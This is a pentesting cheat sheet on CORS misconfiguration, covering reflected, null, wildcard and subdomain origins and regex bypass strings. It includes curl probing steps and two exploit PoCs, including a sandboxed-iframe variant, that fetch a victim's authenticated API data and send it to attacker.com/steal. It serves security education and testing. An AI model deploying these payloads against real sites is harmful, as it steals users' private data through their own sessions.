# 🌐 CORS Misconfiguration

## Overview

Cross-Origin Resource Sharing (CORS) misconfigurations allow malicious websites to make cross-origin requests to a target API and read sensitive data, bypassing the Same-Origin Policy.

---

## How CORS Works

```
Browser checks before cross-origin request:
→ Sends OPTIONS preflight (for non-simple requests)
→ Server responds with Access-Control-Allow-Origin header
→ If origin is allowed, browser sends the actual request
```

---

## Vulnerable Configurations

### Reflected Origin

```http
# Request
GET /api/user HTTP/1.1
Origin: https://attacker.com

# Vulnerable response
Access-Control-Allow-Origin: https://attacker.com   ← echoes attacker origin!
Access-Control-Allow-Credentials: true
```

### Null Origin

```http
# Request
Origin: null

# Vulnerable response
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true

# Exploit: Use iframe with sandbox (generates null origin)
```

### Wildcard with Credentials

```http
# INVALID but sometimes implemented by mistake
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true
# Browsers block this, but some custom clients don't
```

### Subdomain Whitelisting with Takeover

```
# Whitelisted: *.target.com
# Attacker took over: blog.target.com
# blog.target.com can now read API responses with victim's credentials
```

### Weak Origin Validation (Regex Bypass)

```
# Validation: startsWith("https://target.com")
Origin: https://target.com.attacker.com  ← passes!

# Validation: endsWith(".target.com")
Origin: https://attackertarget.com  ← passes if regex is wrong!

# Validation: includes("target.com")
Origin: https://attacker.com?target.com  ← may pass!
```

---

## Exploitation PoC

```html
<!-- Host on attacker.com -->
<script>
  fetch("https://target.com/api/user", {
    credentials: "include"   // Send victim's cookies
  })
  .then(r => r.text())
  .then(data => {
    fetch("https://attacker.com/steal?d=" + btoa(data));
  });
</script>
```

### Null Origin Exploit (Sandboxed iframe)

```html
<iframe sandbox="allow-scripts" srcdoc="
<script>
  fetch('https://target.com/api/user', {credentials: 'include'})
    .then(r => r.json())
    .then(d => fetch('https://attacker.com/steal?d=' + JSON.stringify(d)));
</script>
"></iframe>
```

---

## Testing Steps

```bash
# Step 1: Send request with custom Origin
curl -H "Origin: https://attacker.com" \
     -H "Cookie: session=YOUR_SESSION" \
     -I https://target.com/api/user

# Step 2: Check response headers
# Look for:
Access-Control-Allow-Origin: https://attacker.com
Access-Control-Allow-Credentials: true

# Step 3: Try null origin
curl -H "Origin: null" -I https://target.com/api/user

# Step 4: Try subdomain variations
curl -H "Origin: https://evil.target.com" -I https://target.com/api/user
curl -H "Origin: https://target.com.evil.com" -I https://target.com/api/user
```

---

## Checklist

- [ ] Send custom `Origin` header to all API endpoints
- [ ] Check if `ACAO` mirrors the origin value
- [ ] Check if `Access-Control-Allow-Credentials: true` is set
- [ ] Try `Origin: null` (sandboxed iframe exploit)
- [ ] Try origin variations: `target.com.attacker.com`, `evil-target.com`
- [ ] Try subdomains: `evil.target.com`
- [ ] Check pre-flight OPTIONS responses
- [ ] Test both authenticated and unauthenticated endpoints
- [ ] Write PoC to demonstrate actual data exfiltration

---

## References

- [PortSwigger CORS Labs](https://portswigger.net/web-security/cors)
- [HackTricks - CORS](https://book.hacktricks.xyz/pentesting-web/cors-bypass)
- [OWASP CORS Guide](https://owasp.org/www-community/attacks/CORS_OriginHeaderScrutiny)
